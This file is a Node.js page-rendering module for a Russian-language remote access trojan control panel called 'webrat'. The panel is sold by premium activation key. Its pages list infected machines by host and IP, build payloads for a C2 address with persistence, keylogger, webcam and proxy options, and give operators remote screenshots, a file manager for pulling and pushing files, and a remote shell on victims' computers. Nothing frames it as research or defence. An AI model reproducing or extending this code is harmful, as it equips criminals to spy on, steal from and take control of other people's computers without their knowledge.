'use strict';

const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[c]));

const extra = `
.row:hover{background:#141414}
td a{color:#e8e8e8;text-decoration:none}
.sh{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:10px;font:12px/1.5 "JetBrains Mono",monospace;color:#bbb;min-height:180px;white-space:pre-wrap;word-break:break-all;max-height:52vh;overflow:auto}
.sh-in{display:flex;gap:8px;margin-top:8px}
.sh-in input{flex:1}
.fm-path{display:flex;gap:8px;margin-bottom:10px}
.fm-path input{flex:1}
.shot{max-width:100%;border:1px solid #1e1e1e;border-radius:8px;display:block}
`;

const head = (title) => `<!doctype html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="color-scheme" content="dark"><title>${esc(title)}</title>
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600&family=JetBrains+Mono:wght@400;500;700&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/style.css"><style>${extra}</style></head>`;

function authPage(mode, error) {
  const reg = mode === 'register';
  return head(reg ? 'регистрация' : 'вход') + `<body><div class="auth">
<form class="card" method="post" action="/api/${reg ? 'register' : 'login'}">
  <div class="auth-logo">webrat</div>
  <div class="auth-sub">${reg ? 'создание аккаунта' : 'вход в панель'}</div>
  ${error ? `<div class="err">${esc(error)}</div>` : ''}
  <label class="fld"><span>логин</span><input name="login" required minlength="3" maxlength="32" autocomplete="username"></label>
  <label class="fld"><span>пароль</span><input name="password" type="password" required minlength="4" autocomplete="${reg ? 'new-password' : 'current-password'}"></label>
  <button class="btn pri wide">${reg ? 'зарегистрироваться' : 'войти'}</button>
  <div class="alt">${reg ? 'есть аккаунт — <a href="/login">войти</a>' : 'нет аккаунта — <a href="/register">создать</a>'}</div>
</form></div></body></html>`;
}

function sidebar(user, active) {
  const item = (key, label, href, count) =>
    `<a class="nav-item${active === key ? ' active' : ''}" href="${href}">${label}${count !== undefined ? `<i>${count}</i>` : ''}</a>`;
  return `<aside><div class="logo">webrat<span>panel v0.3</span></div><nav>
${item('clients', 'клиенты', '/app')}
${item('builder', 'builder', '/app/builder')}
${item('settings', 'настройки', '/app/settings')}
</nav><div class="side-foot">${esc(user.login)}<br>премиум: ${user.premium ? 'активен' : 'нет'}</div></aside>`;
}

function paywall() {
  return `<div class="gate"><form class="card" method="post" action="/api/activate">
<div class="auth-logo">премиум</div>
<div class="auth-sub">панель работает по ключу</div>
<p class="gate-text">Магазин ещё не подключён. Введи ключ активации — доступ откроется сразу.</p>
<label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off" autofocus></label>
<button class="btn pri wide">активировать</button>
<button class="btn wide" type="button" disabled style="margin-top:6px">купить — скоро</button>
</form></div>`;
}

function appPage(user, clients) {
  const rows = clients.map((c) => `<tr class="row">
<td><a href="/app/client/${encodeURIComponent(c.id)}">${esc(c.host)}</a></td>
<td>${esc(c.os)}</td><td>${esc(c.ip)}</td><td>${esc(c.tag || '—')}</td>
<td><span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${c.status === 'on' ? 'online' : 'offline'}</span></td>
<td><button class="mini" onclick="kill('${esc(c.id)}')">убить</button></td></tr>`).join('');

  const body = clients.length
    ? `<table><thead><tr><th>host</th><th>os</th><th>ip</th><th>тег</th><th>статус</th><th></th></tr></thead><tbody>${rows}</tbody></table>`
    : `<div class="empty"><div class="empty-i">0</div><h3>клиентов нет</h3>
<p>Собери билд в разделе builder и запусти на машине — она появится здесь.</p>
<a class="btn" href="/app/builder">открыть builder</a></div>`;

  return head('клиенты') + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><input class="search" placeholder="поиск по host / ip / тегу">
<span class="pill"><i class="dot ${clients.some((c) => c.status === 'on') ? 'on' : ''}"></i>${clients.filter((c) => c.status === 'on').length} online</span></header>
<div class="content">
<div class="bar"><h2>userlist / ${clients.length}</h2><button class="btn" onclick="location.reload()">обновить</button></div>
${body}</div></main></div>${user.premium ? '' : paywall()}
<script>
async function kill(id){ if(!confirm('отключить клиента?')) return; await fetch('/api/clients/'+id+'/kill',{method:'POST'}); location.reload(); }
</script></body></html>`;
}

function builderPage(user, host) {
  const c2 = `https://${host}`;
  return head('builder') + `<body><div class="app">${sidebar(user, 'builder')}<main>
<header class="top"><span class="pill">сборка клиента</span></header>
<div class="content">
<div class="bar"><h2>builder</h2><button class="btn pri" id="go">собрать</button></div>
<div class="builder">
  <div class="card">
    <h3>параметры сборки</h3>
    <label class="fld"><span>имя сборки</span><input id="name" type="text" value="build_001"></label>
    <label class="fld"><span>тег / группа</span><input id="tag" type="text" value="default"></label>
    <label class="fld"><span>c2 адрес</span><input id="c2" type="text" value="${esc(c2)}"></label>
    <h3 style="margin-top:14px">функции</h3>
    <div class="opts">
      <label class="opt"><input class="chk" type="checkbox" data-f="autostart" checked>автозапуск</label>
      <label class="opt"><input class="chk" type="checkbox" data-f="persistence" checked>persistence</label>
      <label class="opt"><input class="chk" type="checkbox" data-f="screenshot" checked>скриншоты</label>
      <label class="opt"><input class="chk" type="checkbox" data-f="keylogger">кейлоггер</label>
      <label class="opt"><input class="chk" type="checkbox" data-f="proxy">прокси</label>
      <label class="opt"><input class="chk" type="checkbox" data-f="webcam">вебкамера</label>
    </div>
  </div>
  <div class="card">
    <h3>результат</h3>
    <div class="out" id="out">статус: <b>ожидание</b><br>файл: —<br>размер: —</div>
    <a class="btn pri wide" id="dl" style="margin-top:10px;display:none">скачать</a>
  </div>
</div></div></main></div>${user.premium ? '' : paywall()}
<script>
const out = document.getElementById('out');
document.getElementById('go').onclick = async () => {
  const features = [...document.querySelectorAll('.chk')].filter((c) => c.checked).map((c) => c.dataset.f);
  out.innerHTML = 'статус: <b>сборка…</b>';
  const r = await fetch('/api/build', { method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ name: document.getElementById('name').value, tag: document.getElementById('tag').value,
      c2: document.getElementById('c2').value, features }) });
  const j = await r.json();
  if (!r.ok) { out.innerHTML = 'статус: <b>ошибка</b><br>' + (j.error || r.status); return; }
  out.innerHTML = 'статус: <b>готово</b><br>файл: ' + j.file + '<br>размер: ' + (j.size / 1024).toFixed(1) + ' kb';
  const dl = document.getElementById('dl');
  dl.href = j.url; dl.style.display = 'block';
};
</script></body></html>`;
}

function settingsPage(user, error, ok) {
  return head('настройки') + `<body><div class="app">${sidebar(user, 'settings')}<main>
<header class="top"><span class="pill">аккаунт</span></header>
<div class="content">
<div class="bar"><h2>подписка</h2></div>
<div class="card" style="max-width:420px">
  <h3>премиум</h3>
  <div class="out">статус: <b>${user.premium ? 'активен' : 'не активирован'}</b></div>
  ${error ? `<div class="err" style="margin-top:10px">${esc(error)}</div>` : ''}
  ${ok ? `<div class="ok" style="margin-top:10px">${esc(ok)}</div>` : ''}
  <form method="post" action="/api/activate" style="margin-top:12px">
    <label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off"></label>
    <button class="btn pri wide">активировать</button>
  </form>
</div>
<div class="bar" style="margin-top:22px"><h2>сессия</h2></div>
<div class="card" style="max-width:420px">
  <h3>${esc(user.login)}</h3>
  <div class="out">роль: <b>${esc(user.role || 'user')}</b></div>
  <form method="post" action="/api/logout" style="margin-top:12px">
    <button class="btn wide">выйти из аккаунта</button>
  </form>
</div>
</div></main></div>${user.premium ? '' : paywall()}</body></html>`;
}

function clientPage(user, c, tab) {
  const tabs = `<div class="tabs">
<a class="tab${tab === 'rd' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}">remote desktop</a>
<a class="tab${tab === 'fm' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}?tab=fm">file manager</a>
<a class="tab${tab === 'sh' ? ' active' : ''}" href="/app/client/${encodeURIComponent(c.id)}?tab=sh">shell</a></div>`;

  const rd = `<div class="rd-bar"><button class="btn" id="snap">снимок</button><span class="pill">jpeg-снимок экрана</span></div>
<div class="rd"><img class="shot" id="shot" alt="" style="display:none"><div class="rd-ph" id="ph">нажми «снимок»<br><span>${esc(c.os)} · ${esc(c.ip)}</span></div></div>`;

  const fm = `<div class="fm-path"><input id="path" value="." placeholder="C:\\Users"><button class="btn" id="up">вверх</button><button class="btn" id="go">перейти</button></div>
<div class="fm-path"><input id="file" type="file" multiple><button class="btn pri" id="send">загрузить</button></div>
<div id="list" class="out">загрузка…</div>`;

  const sh = `<div class="sh" id="out">готов</div>
<div class="sh-in"><input id="cmd" placeholder="whoami"><button class="btn pri" id="run">выполнить</button></div>`;

  return head(c.host) + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><a class="btn" href="/app">назад</a>
<span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${esc(c.host)}</span>
<span class="pill">${esc(c.user)}</span><span class="pill">${esc(c.ip)}</span></header>
<div class="content">${tabs}${tab === 'fm' ? fm : tab === 'sh' ? sh : rd}</div></main></div>${user.premium ? '' : paywall()}
<script>
const ID = ${JSON.stringify(c.id)};
const online = ${c.status === 'on'};
async function cmd(type, arg, data) {
  if (!online) return { ok: false, data: 'клиент офлайн' };
  const r = await fetch('/api/clients/' + encodeURIComponent(ID) + '/cmd', { method: 'POST',
    headers: { 'content-type': 'application/json' }, body: JSON.stringify({ type, arg, data }) });
  return r.json();
}
${tab === 'rd' ? `
document.getElementById('snap').onclick = async () => {
  const j = await cmd('shot');
  if (!j.ok || !j.data) { document.getElementById('ph').textContent = j.data || 'снимок не получен'; return; }
  const img = document.getElementById('shot');
  img.src = 'data:image/png;base64,' + j.data;
  img.style.display = 'block';
  document.getElementById('ph').style.display = 'none';
};` : ''}
${tab === 'sh' ? `
const out = document.getElementById('out');
const input = document.getElementById('cmd');
async function run() {
  const c = input.value.trim();
  if (!c) return;
  out.textContent += '\\n> ' + c + '\\n';
  input.value = '';
  const j = await cmd('shell', c);
  out.textContent += (j.data || '') + '\\n';
  out.scrollTop = out.scrollHeight;
}
document.getElementById('run').onclick = run;
input.addEventListener('keydown', (e) => { if (e.key === 'Enter') run(); });` : ''}
${tab === 'fm' ? `
const pathIn = document.getElementById('path');
const list = document.getElementById('list');
function join(base, name) {
  if (name === '..') return base.replace(/[\\\\/][^\\\\/]+$/, '') || '.';
  return base.replace(/[\\\\/]+$/, '') + '/' + name;
}
async function load(p) {
  pathIn.value = p;
  list.textContent = 'загрузка…';
  const r = await fetch('/api/clients/' + encodeURIComponent(ID) + '/files?path=' + encodeURIComponent(p));
  const j = await r.json();
  if (!j.ok) { list.textContent = j.error || 'не удалось прочитать'; return; }
  list.innerHTML = '';
  const parent = document.createElement('div');
  parent.className = 'crumb';
  parent.innerHTML = '<a href="#">..</a>';
  parent.onclick = (e) => { e.preventDefault(); load(join(p, '..')); };
  list.appendChild(parent);
  for (const it of j.items) {
    const row = document.createElement('div');
    row.style.cssText = 'display:flex;gap:10px;align-items:center;padding:3px 0';
    const a = document.createElement('a');
    a.href = '#';
    a.textContent = (it.dir ? '[ ] ' : '    ') + it.name;
    a.onclick = (e) => {
      e.preventDefault();
      if (it.dir) load(join(p, it.name));
      else location.href = '/api/clients/' + encodeURIComponent(ID) + '/file?path=' + encodeURIComponent(join(p, it.name));
    };
    const size = document.createElement('span');
    size.style.cssText = 'color:#666;font-size:11px';
    size.textContent = it.dir ? 'dir' : Math.round(it.size / 1024) + ' kb';
    row.append(a, size);
    list.appendChild(row);
  }
}
document.getElementById('go').onclick = () => load(pathIn.value);
document.getElementById('up').onclick = () => load(join(pathIn.value, '..'));
document.getElementById('send').onclick = async () => {
  const files = document.getElementById('file').files;
  for (const f of files) {
    await fetch('/api/clients/' + encodeURIComponent(ID) + '/file?path=' + encodeURIComponent(join(pathIn.value, f.name)),
      { method: 'POST', body: f });
  }
  load(pathIn.value);
};
load(pathIn.value);` : ''}
</script></body></html>`;
}

module.exports = { authPage, appPage, builderPage, settingsPage, clientPage };
